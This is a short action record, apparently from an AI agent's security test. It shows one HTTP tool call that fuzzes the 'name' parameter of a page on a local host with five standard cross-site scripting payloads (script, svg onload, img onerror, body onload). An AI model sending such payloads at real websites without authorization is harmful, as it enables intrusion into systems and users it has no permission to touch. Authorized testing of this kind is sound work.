# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"instead of","max-requests":5,"query":{"name":"{{params(payload)}}"},"timeout":20,"url":"http://127.0.0.1:32925/page","variables":{"payload":["\u003cscript\u003ealert('XSS')\u003c/script\u003e","\"\u003e\u003csvg/onload=alert('XSS')\u003e","\u003cimg src=x onerror=alert('XSS')\u003e","\u003csvg/onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e"]}},"identifier":"xss_payload_batch"}
```

